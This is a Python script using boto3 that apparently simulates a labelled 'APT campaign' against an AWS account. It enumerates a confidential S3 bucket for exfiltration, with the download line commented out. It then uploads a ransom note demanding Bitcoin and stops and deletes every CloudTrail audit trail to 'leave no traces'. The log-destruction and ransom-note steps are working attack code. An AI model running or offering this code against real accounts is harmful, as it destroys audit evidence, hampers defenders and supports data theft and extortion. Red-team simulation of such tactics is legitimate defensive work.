import boto3
import time

# initialize session with credentials
session = boto3.Session(
    aws_access_key_id="<ACCESS_KEY>",
    aws_secret_access_key="<SECRET_KEY>",
    region_name="us-east-1"
)

s3_client = session.client('s3')
cloudtrail_client = session.client('cloudtrail')

target_bucket = "company-confidential-data-apt-target"

print("[+] Starting APT Campaign (Threat 11)...")

# data extraction
print("\n[1] Exfiltrating data...")
try:
    response = s3_client.list_objects_v2(Bucket=target_bucket)
    if 'Contents' in response:
        for obj in response['Contents']:
            file_key = obj['Key']
            print(f"    -> Downloading: {file_key}")
            # real command: s3_client.download_file(target_bucket, file_key, f"/tmp/{file_key}")
    print("[V] Data exfiltration successful.")
except Exception as e:
    print(f"[X] S3 access error: {e}")

# ránommware 
print("\n[2] Deploying Ransomware decoy...")
ransomware_note = "SYSTEM ENCRYPTED. PAY BITCOIN TO RECOVER DATA."
try:
    # Upload ransom note to deceive defender
    s3_client.put_object(
        Bucket=target_bucket,
        Key="README_RANSOMWARE.txt",
        Body=ransomware_note.encode('utf-8')
    )
    print("    -> Uploaded: README_RANSOMWARE.txt")
    print("[V] Ransomware decoy deployed.")
except Exception as e:
    print(f"[X] Failed to create Ransomware note: {e}")


# wipe and anti forensics
print("\n[3] Starting wiper process (covering tracks)...")
try:
    trails = cloudtrail_client.describe_trails()['trailList']
    for trail in trails:
        trail_arn = trail['TrailARN']
        trail_name = trail['Name']
        
        print(f"    -> Audit Trail found: {trail_name}. Disabling...")
        # stop logging immediately
        cloudtrail_client.stop_logging(Name=trail_arn)
        time.sleep(2) # Wait for API state update
        
        # delete trail completely to destroy config evidence
        print(f"    -> Deleting Trail completely: {trail_name}...")
        cloudtrail_client.delete_trail(Name=trail_arn)
        
    print("[V] Audit logs successfully destroyed.")
except Exception as e:
    print(f"[X] CloudTrail manipulation error: {e}")

print("\n[+] CAMPAIGN COMPLETED. NO TRACES LEFT.")